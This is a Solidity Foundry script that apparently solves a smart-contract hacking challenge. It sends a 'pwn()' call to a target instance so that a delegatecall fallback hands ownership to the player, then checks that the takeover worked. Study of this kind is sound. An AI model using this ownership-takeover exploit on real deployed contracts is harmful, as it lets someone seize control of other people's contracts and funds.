// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";

interface IDelegation {
    function owner() external view returns (address);
}

contract DelegationSolve is Script {
    function run(address instance) external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address player = vm.addr(pk);

        vm.startBroadcast(pk);

        (bool ok,) = instance.call(abi.encodeWithSignature("pwn()"));
        require(ok);

        vm.stopBroadcast();

        require(IDelegation(instance).owner() == player);
    }
}
